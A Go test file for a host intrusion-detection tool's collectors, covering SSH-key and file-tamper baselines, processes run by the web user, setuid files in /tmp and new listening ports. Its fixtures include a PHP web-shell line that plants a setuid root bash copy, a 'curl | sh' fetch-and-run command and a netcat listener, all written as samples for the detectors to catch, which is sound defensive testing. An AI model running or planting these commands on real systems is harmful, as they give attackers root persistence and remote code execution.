package collector

import (
	"context"
	"os"
	"path/filepath"
	"regexp"
	"runtime"
	"testing"
	"time"

	"github.com/andrastuff/sentinel-guard/internal/config"
	"github.com/andrastuff/sentinel-guard/internal/event"
)

type regexpType = regexp.Regexp

func TestPersistenceBaselineChangeIOCAndUnknownKey(t *testing.T) {
	dir := t.TempDir()
	keys := filepath.Join(dir, "root", ".ssh", "authorized_keys")
	services := filepath.Join(dir, "www", "app", "bootstrap", "cache", "services.php")
	known := filepath.Join(dir, "known_keys.txt")
	team := "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGxeeHo5nUN1CVrc6lN6zZ1uTKUpJIwvAl7yRCvG4k0v alice@example.test\n"
	writeFile(t, keys, team)
	writeFile(t, known, team)
	writeFile(t, services, "<?php return [];\n")
	ioc, _ := config.CompileAll(config.Defaults().Collectors.Persistence.IOC)
	c := &Persistence{
		Watch: []WatchRule{
			{Glob: filepath.Join(dir, "root", ".ssh", "authorized_keys*"), Severity: event.Critical},
			{Glob: filepath.Join(dir, "www", "*", "bootstrap", "cache", "*.php"), Severity: event.Warn, ScanIOC: true},
		},
		IOC: ioc, KnownKeysFile: known, Interval: time.Minute,
	}
	obs, state, err := c.Collect(context.Background(), "", time.Now())
	if err != nil || len(obs) != 1 || obs[0].RuleID != "persistence.baseline" {
		t.Fatalf("baseline: %+v %v", obs, err)
	}
	obs, state, _ = c.Collect(context.Background(), state, time.Now())
	if len(obs) != 0 {
		t.Fatalf("unchanged files must be quiet: %+v", obs)
	}
	appendFile(t, keys, attackerKey+"\n")
	writeFile(t, services, `<?php @system('cp /bin/bash /tmp/.rootbash; chmod 4755 /tmp/.rootbash'); /*X_ARTX_THOT*/ return [];`)
	obs, _, _ = c.Collect(context.Background(), state, time.Now())
	got := map[string]int{}
	for _, o := range obs {
		got[o.RuleID]++
		if o.RuleID == "persistence.ssh_key_unknown" {
			list := o.Attributes["unknown_keys"].([]map[string]string)
			if len(list) != 1 || list[0]["fingerprint"] != "SHA256:Nee/TEsm50vQb6bhdGn5P4d957FFhdw7I++P7HK+SX4" {
				t.Errorf("unexpected unknown keys %v", list)
			}
		}
	}
	if got["persistence.modified"] != 2 || got["persistence.ioc"] != 1 || got["persistence.ssh_key_unknown"] != 1 {
		t.Fatalf("got %v", got)
	}
}

func TestRefreshPersistenceBaseline(t *testing.T) {
	dir := t.TempDir()
	managed := filepath.Join(dir, "PANDUAN.md")
	other := filepath.Join(dir, "crontab")
	known := filepath.Join(dir, "known_keys.txt")
	writeFile(t, managed, "v1\n")
	writeFile(t, other, "ok\n")
	writeFile(t, known, "")
	c := &Persistence{
		Watch: []WatchRule{
			{Glob: filepath.Join(dir, "*"), Severity: event.Critical},
		},
		KnownKeysFile: known, Interval: time.Minute,
	}
	_, state, err := c.Collect(context.Background(), "", time.Now())
	if err != nil {
		t.Fatal(err)
	}
	// Simulasi upgrade: file terkelola berubah + satu file baru + satu dihapus.
	added := filepath.Join(dir, "AGENT.md")
	writeFile(t, managed, "v2\n")
	writeFile(t, added, "agent guide\n")
	updated, ok := RefreshPersistenceBaseline(state, []string{managed, added, filepath.Join(dir, "stale.bak")}, nil)
	if !ok {
		t.Fatal("expected RefreshPersistenceBaseline to succeed")
	}
	obs, state2, err := c.Collect(context.Background(), updated, time.Now())
	if err != nil {
		t.Fatal(err)
	}
	if len(obs) != 0 {
		t.Fatalf("upgraded managed files must not alert, got %+v", obs)
	}
	// File di luar daftar kelola tetap memicu alert bila dimodifikasi.
	writeFile(t, other, "tampered\n")
	obs, _, err = c.Collect(context.Background(), state2, time.Now())
	if err != nil {
		t.Fatal(err)
	}
	if len(obs) != 1 || obs[0].RuleID != "persistence.modified" || obs[0].Attributes["path"] != other {
		t.Fatalf("expected modification of non-managed file to alert, got %+v", obs)
	}
}

func TestRefreshPersistenceBaselineKeepsPreInstallTampering(t *testing.T) {
	dir := t.TempDir()
	conf := filepath.Join(dir, "sentinel.conf")
	guide := filepath.Join(dir, "PANDUAN.md")
	known := filepath.Join(dir, "known_keys.txt")
	writeFile(t, conf, "SMTP_TO=tim@example.com\n")
	writeFile(t, guide, "v1\n")
	writeFile(t, known, "")
	c := &Persistence{Watch: []WatchRule{{Glob: filepath.Join(dir, "*"), Severity: event.Critical}},
		KnownKeysFile: known, Interval: time.Minute}
	_, state, err := c.Collect(context.Background(), "", time.Now())
	if err != nil {
		t.Fatal(err)
	}
	// Seseorang mengubah konfigurasi saat daemon berhenti, sebelum upgrade.
	writeFile(t, conf, "SMTP_TO=penyerang@example.net\n")
	paths := []string{conf, guide}
	before := FileHashes(paths)
	// Install lalu menulis ulang keduanya.
	writeFile(t, conf, "# penjelasan baru\nSMTP_TO=penyerang@example.net\n")
	writeFile(t, guide, "v2\n")
	updated, ok := RefreshPersistenceBaseline(state, paths, before)
	if !ok {
		t.Fatal("refresh failed")
	}
	obs, _, err := c.Collect(context.Background(), updated, time.Now())
	if err != nil {
		t.Fatal(err)
	}
	if len(obs) != 1 || obs[0].Attributes["path"] != conf {
		t.Fatalf("pre-install change to config must still alert (and guide must not), got %+v", obs)
	}
}

func TestProcessUnexpectedWebUser(t *testing.T) {
	proc := t.TempDir()
	passwd := filepath.Join(t.TempDir(), "passwd")
	writeFile(t, passwd, "root:x:0:0::/root:/bin/bash\nwww-data:x:33:33::/var/www:/usr/sbin/nologin\n")
	mk := func(pid, uid, cmd string) {
		writeFile(t, filepath.Join(proc, pid, "status"), "Name:\tx\nUid:\t"+uid+"\t"+uid+"\t"+uid+"\t"+uid+"\n")
		writeFile(t, filepath.Join(proc, pid, "cmdline"), cmd)
	}
	mk("100", "33", "php-fpm: pool www\x00")
	mk("101", "33", "/usr/bin/php\x00/var/www/app.example.test/artisan\x00schedule:run\x00")
	mk("102", "33", "bash\x00-c\x00curl http://x/s.sh | sh\x00")
	mk("103", "0", "bash\x00")
	mk("104", "33", "nc\x00-l\x002222\x00--password=hunter2\x00")
	mk("105", "33", "/usr/local/bin/report-gen\x00--daily\x00")
	cfg := config.Defaults()
	config.ApplyProfiles(&cfg, config.Host{Root: t.TempDir()}, "nginx", "php", "laravel")
	allow, _ := config.CompileAll(cfg.Collectors.Process.Allow)
	tmp := t.TempDir()
	c := &Process{ProcRoot: proc, PasswdPath: passwd, WatchUsers: []string{"www-data"}, Allow: allow,
		Suspicious: config.SuspiciousExec, TmpDirs: []string{tmp}, Interval: time.Second}
	obs, _, err := c.Collect(context.Background(), "", time.Now())
	if err != nil {
		t.Fatal(err)
	}
	sev := map[string]string{}
	for _, o := range obs {
		sev[o.Attributes["pid"].(string)] = string(o.Severity)
	}
	if len(obs) != 3 || sev["102"] != "critical" || sev["104"] != "critical" || sev["105"] != "warn" {
		t.Fatalf("want bash+nc critical, unknown tool warn, artisan/php-fpm allowed; got %v", sev)
	}
	for _, o := range obs {
		if o.RuleID != "process.unexpected_user" {
			t.Errorf("rule %s", o.RuleID)
		}
		if s, _ := o.Attributes["cmdline"].(string); regexp.MustCompile(`hunter2`).MatchString(s) {
			t.Errorf("password not redacted: %s", s)
		}
	}
}

func TestProcessSetuidInTmp(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("setuid bit tidak ada di Windows")
	}
	tmp := t.TempDir()
	f := filepath.Join(tmp, ".rootbash")
	writeFile(t, f, "x")
	if err := os.Chmod(f, 0o755|os.ModeSetuid); err != nil {
		t.Skip(err)
	}
	c := &Process{ProcRoot: t.TempDir(), TmpDirs: []string{tmp}, Interval: time.Second}
	obs, _, _ := c.Collect(context.Background(), "", time.Now())
	if len(obs) != 1 || obs[0].RuleID != "process.tmp_setuid" {
		t.Fatalf("got %+v", obs)
	}
}

func TestListenNewPort(t *testing.T) {
	proc := t.TempDir()
	header := "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n"
	row := func(addr, st, inode string) string {
		return "   0: " + addr + " 00000000:0000 " + st + " 00000000:00000000 00:00000000 00000000     0        0 " + inode + " 1 0 0 0\n"
	}
	writeFile(t, filepath.Join(proc, "net", "tcp"), header+row("00000000:0016", "0A", "11")+row("0100007F:1F90", "01", "12"))
	writeFile(t, filepath.Join(proc, "net", "tcp6"), header)
	c := &Listen{ProcRoot: proc, Interval: time.Minute}
	obs, state, err := c.Collect(context.Background(), "", time.Now())
	if err != nil || len(obs) != 0 {
		t.Fatalf("baseline: %v %v", obs, err)
	}
	writeFile(t, filepath.Join(proc, "net", "tcp"), header+row("00000000:0016", "0A", "11")+row("00000000:46A0", "0A", "13"))
	obs, _, _ = c.Collect(context.Background(), state, time.Now())
	if len(obs) != 1 || obs[0].Attributes["listen"] != "0.0.0.0:18080" {
		t.Fatalf("got %+v", obs)
	}
	if a, ok := decodeAddr("00000000000000000000000001000000:0050", true); !ok || a != "[::1]:80" {
		t.Fatalf("ipv6 decode got %q", a)
	}
}

func TestListenPortReopenedBySameProgramIsQuiet(t *testing.T) {
	proc := t.TempDir()
	header := "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n"
	row := func(addr, inode string) string {
		return "   0: " + addr + " 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 " + inode + " 1 0 0 0\n"
	}
	owner := func(pid, comm, inode string) {
		writeFile(t, filepath.Join(proc, pid, "comm"), comm+"\n")
		fd := filepath.Join(proc, pid, "fd")
		if err := os.MkdirAll(fd, 0o755); err != nil {
			t.Fatal(err)
		}
		_ = os.Remove(filepath.Join(fd, "3"))
		if err := os.Symlink("socket:["+inode+"]", filepath.Join(fd, "3")); err != nil {
			t.Skip("symlink tidak tersedia:", err)
		}
	}
	writeFile(t, filepath.Join(proc, "net", "tcp6"), header)
	const port = "00000000:0DAE" // 0.0.0.0:3502
	c := &Listen{ProcRoot: proc, Interval: time.Minute}
	now := time.Now()
	collect := func(state string) ([]Observation, string) {
		t.Helper()
		now = now.Add(time.Minute)
		obs, next, err := c.Collect(context.Background(), state, now)
		if err != nil {
			t.Fatal(err)
		}
		return obs, next
	}

	writeFile(t, filepath.Join(proc, "net", "tcp"), header)
	_, state := collect("") // baseline tanpa port
	owner("100", "docker-proxy", "21")
	writeFile(t, filepath.Join(proc, "net", "tcp"), header+row(port, "21"))
	obs, state := collect(state)
	if len(obs) != 1 {
		t.Fatalf("first open must alert, got %+v", obs)
	}
	// container dibuat ulang: port hilang lalu muncul lagi oleh docker-proxy baru
	writeFile(t, filepath.Join(proc, "net", "tcp"), header)
	_, state = collect(state)
	owner("200", "docker-proxy", "22")
	writeFile(t, filepath.Join(proc, "net", "tcp"), header+row(port, "22"))
	if obs, state = collect(state); len(obs) != 0 {
		t.Fatalf("same program reopening the port must be quiet, got %+v", obs)
	}
	// port yang sama kini dibuka program lain
	writeFile(t, filepath.Join(proc, "net", "tcp"), header)
	_, state = collect(state)
	owner("300", "nc", "23")
	writeFile(t, filepath.Join(proc, "net", "tcp"), header+row(port, "23"))
	if obs, _ = collect(state); len(obs) != 1 || obs[0].Attributes["process_before"] != "docker-proxy" {
		t.Fatalf("different program on a remembered port must alert, got %+v", obs)
	}
}
